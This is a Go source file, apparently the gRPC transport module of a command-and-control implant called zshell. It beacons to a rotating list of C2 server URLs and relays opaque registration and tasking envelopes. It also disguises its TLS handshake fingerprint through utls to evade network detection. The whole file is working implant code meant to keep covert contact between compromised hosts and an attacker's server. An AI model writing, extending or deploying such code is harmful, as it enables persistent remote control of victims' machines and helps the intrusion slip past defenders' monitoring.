//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"context"
	"fmt"
	"strings"
	"sync"
	"time"

	"github.com/r0si/zshell/pkg/c2pb"
	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/credentials/insecure"
)

var (
	grpcMu   sync.Mutex
	grpcConn *grpc.ClientConn
	grpcCli  c2pb.C2ServiceClient
	grpcAddr string
)

func initGRPCClient(rawURL string) error {
	grpcMu.Lock()
	defer grpcMu.Unlock()

	useTLS := strings.HasPrefix(rawURL, "grpcs://")
	addr := rawURL
	addr = strings.TrimPrefix(addr, "grpc://")
	addr = strings.TrimPrefix(addr, "grpcs://")
	addr = strings.TrimPrefix(addr, "tcp://")

	if grpcConn != nil && grpcAddr == addr {
		return nil
	}

	closeGRPCLocked()

	var creds credentials.TransportCredentials
	if useTLS {
		// grpcs://: TLS on, via utls so the handshake uses a realistic
		// ClientHello instead of the Go-stdlib fingerprint.
		creds = &utlsCreds{}
	} else {
		// grpc:// plain: lab-only insecure transport
		creds = insecure.NewCredentials()
	}

	dialOpts := []grpc.DialOption{
		grpc.WithTransportCredentials(creds),
		grpc.WithDefaultCallOptions(
			grpc.MaxCallRecvMsgSize(16*1024*1024),
			grpc.MaxCallSendMsgSize(16*1024*1024),
			grpc.ForceCodec(c2pb.JSONCodec),
		),
	}

	// NewClient is the modern constructor (DialContext is deprecated): it
	// never blocks, and the connection materializes lazily on the first
	// RPC. grpcSendBeacon's per-beacon 30s deadline bounds that first
	// connect, so the legacy 10s eager-dial timeout retires with the
	// deprecated API instead of leaking state-machine dial failures here.
	conn, err := grpc.NewClient(addr, dialOpts...)
	if err != nil {
		return fmt.Errorf("gRPC client init failed: %w", err)
	}

	grpcConn = conn
	grpcCli = c2pb.NewC2ServiceClient(conn)
	grpcAddr = addr

	if Debug {
		mode := "insecure"
		if useTLS {
			mode = "tls"
		}
		logDebugf("[gRPC] Client connected to %s (%s)", addr, mode)
	}

	return nil
}

func closeGRPCLocked() {
	if grpcConn != nil {
		grpcConn.Close()
		grpcConn = nil
	}
	grpcCli = nil
	grpcAddr = ""
}

func closeGRPCClient() {
	grpcMu.Lock()
	defer grpcMu.Unlock()
	closeGRPCLocked()
}

func grpcSendBeacon(body []byte) ([]byte, error) {
	grpcMu.Lock()
	cli := grpcCli
	grpcMu.Unlock()

	if cli == nil {
		return nil, fmt.Errorf("gRPC not initialized")
	}

	if Debug {
		logDebugf("[gRPC] Sending beacon (%d bytes)", len(body))
	}

	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	stream, err := cli.Beacon(ctx)
	if err != nil {
		return nil, fmt.Errorf("gRPC stream open failed: %w", err)
	}
	// Release the server-side stream on every return path; otherwise each
	// beacon leaks a stream until the gRPC connection is torn down.
	defer func() { _ = stream.CloseSend() }()

	// The envelope is relayed verbatim (opaque bytes): handshake/registration
	// frames carry mac/secret_id fields that a struct round-trip would drop.
	if err := stream.Send(&c2pb.Envelope{Payload: body}); err != nil {
		return nil, fmt.Errorf("gRPC send failed: %w", err)
	}

	resp, err := stream.Recv()
	if err != nil {
		return nil, fmt.Errorf("gRPC recv failed: %w", err)
	}

	if Debug {
		logDebugf("[gRPC] Received response (%d bytes)", len(resp.Payload))
	}

	return resp.Payload, nil
}

func sendGRPCBeacon(body []byte) []byte {
	startIdx := int(currentC2Idx.Load())
	urls := c2URLsSnapshot()
	for i := 0; i < len(urls); i++ {
		idx := (startIdx + i) % len(urls)
		c2URL := urls[idx]

		if err := initGRPCClient(c2URL); err != nil {
			if Debug {
				fmt.Printf("[!] gRPC connect to %s failed: %v\n", c2URL, err)
			}
			continue
		}

		resp, err := grpcSendBeacon(body)
		if err != nil {
			if Debug {
				fmt.Printf("[!] gRPC beacon to %s failed: %v\n", c2URL, err)
			}
			closeGRPCClient()
			continue
		}

		currentC2Idx.Store(int32(idx))
		return resp
	}

	if Debug {
		fmt.Println("[!] All gRPC endpoints failed")
	}
	return nil
}
